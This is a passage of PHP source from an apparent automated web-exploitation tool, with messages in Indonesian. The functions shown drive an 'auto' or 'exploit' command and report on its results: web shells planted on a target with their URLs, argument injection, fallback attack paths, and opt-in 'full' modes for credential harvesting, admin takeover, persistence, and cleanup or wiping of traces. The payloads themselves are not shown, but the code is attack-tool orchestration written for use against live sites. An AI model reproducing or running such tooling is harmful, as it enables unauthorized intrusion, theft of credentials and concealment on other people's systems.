            . (!empty($fallback['profile']) ? ' (' . $fallback['profile'] . ')' : '')
            . ((!empty($fallback['reason'])) ? ': ' . $fallback['reason'] : '')
            . ((!empty($fallback['error'])) ? ': ' . $fallback['error'] : ''));
        if ($fskip) dim($fl); elseif (!empty($fallback['ok'])) ok($fl); else warn($fl);
    }
    $shellsInfo = (array) ($res['shells_info'] ?? []);
    if (!$shellsInfo && !empty($res['shells'])) {
        foreach ((array) $res['shells'] as $c) {
            if (is_array($c)) $shellsInfo[] = ['url' => (string) ($c['url'] ?? ''), 'type' => (string) ($c['type'] ?? '')];
        }
    }
    record('auto', [
        'ok' => $okAny,
        'dry_run' => !empty($res['dry_run']),
        'stages' => $stages,
        'secs' => $secs,
        'shell' => $shell ?: null,
        'shells' => $shellsInfo,
        'ics_inject' => $ics,
        'fallback' => $fallback,
        'full' => !empty($opts['auto_full']),
        'cleanup' => !empty($opts['auto_cleanup']) || !empty($opts['auto_wipe']),
        'wipe' => !empty($opts['auto_wipe']),
    ]);
    if ($okAny) {
        if ($shell) {
            ok('auto selesai: shell siap di ' . $shell['url']
                . ($ics && $ics['status'] === 'ok' ? ' + ics args injection OK' : '')
                . (!empty($opts['auto_full']) ? ' [full: upgrade/harvest/wpadmin/persist]' : '')
                . (!empty($opts['auto_wipe']) ? ' [wipe]' : (!empty($opts['auto_cleanup']) ? ' [cleanup]' : '')));
        } elseif (is_array($fallback) && !empty($fallback['ok'])) {
            ok('auto selesai: fallback ' . ($fallback['from'] ?? '?') . ' -> ' . $fallback['to'] . ' OK');
        } else {
            ok('auto selesai: info-inject OK');
        }
    } else {
        bbhx_box('ACCESS DENIED', [
            'result' => 'tidak ada shell / inject yang berhasil (' . $secs . ' dtk)',
            'tip'    => 'cek kredensial (-U/-P), lihat --dry-run, atau --only <slug>',
        ], 'r');
        bad('auto gagal (' . $secs . ' dtk): tidak ada shell / inject yang berhasil');
        dim('coba: cek kredensial (-U/-P), lihat --dry-run untuk plan, atau --only <slug> buat vektor tertentu');
    }
    return $okAny;
}

/** FULL AUTO (aman default; --auto-full/--auto-cleanup/--auto-wipe opt-in). */
function cmd_auto(Http $h, array $opts) {
    $t0 = microtime(true);
    $res = auto_run($h, $opts);
    if (!empty($res['dry_run'])) {
        record('auto', ['ok' => true, 'dry_run' => true, 'stages' => $res['stages'], 'secs' => round(microtime(true) - $t0, 1)]);
        return;
    }
    $fallback = null;
    if (empty($res['ok']) && empty($opts['no_fallback'])) {
        $fallback = auto_fallback_p2s($h, $opts, $res['recon'], $res['stages']);
    }
    $okAny = auto_finalize($h, $res, $opts, $t0, $fallback);
    if (!$okAny) exit(1);
}

/** alias lama: exploit = auto */
function cmd_exploit(Http $h, array $opts) {
    cmd_auto($h, $opts);
}
